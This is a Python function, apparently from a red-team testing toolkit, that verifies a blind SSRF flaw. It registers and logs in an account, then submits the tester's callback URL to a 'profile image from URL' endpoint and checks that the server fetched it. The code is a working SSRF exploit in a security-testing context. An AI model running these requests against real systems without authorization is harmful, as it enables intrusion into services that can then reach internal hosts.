import time
import secrets

from redteam.transport.client import TransportClient
from redteam.verify.callback_listener import CallbackListener


def verify_blind_ssrf(base_url: str, email: str, password: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms SSRF only if the server itself fetches our callback URL and the
    unique token actually arrives at our listener — never on a 200 response alone.
    """
    client = TransportClient(run_id)
    listener = CallbackListener()
    listener.start()
    token = secrets.token_hex(8)
    callback = f"{listener.callback_url}/{token}"

    try:
        # 1. register a throwaway account (ignore errors if it already exists)
        r1 = client.request(
            "POST", f"{base_url}/api/Users",
            json={"email": email, "password": password, "role": "customer"},
        )
        print("REGISTER:", r1.status_code, r1.text[:300])

        # 2. log in to get an auth token
        login = client.request(
            "POST", f"{base_url}/rest/user/login",
            json={"email": email, "password": password},
        )
        print("LOGIN:", login.status_code, login.text[:300])
        auth_token = login.json()["authentication"]["token"]

        # 3. trigger the vulnerable "profile image from URL" feature
        client._client.cookies.set("token", auth_token)
        r3 = client.request(
            "POST", f"{base_url}/profile/image/url",
            data={"imageUrl": callback},
        )
        print("IMAGE:", r3.status_code, r3.text[:300])

        time.sleep(2)  # give the server time to make its own outbound request
        confirmed = listener.received(token)
    finally:
        listener.stop()
        client.close()

    return {"confirmed": confirmed, "token": token, "callback_url": callback}
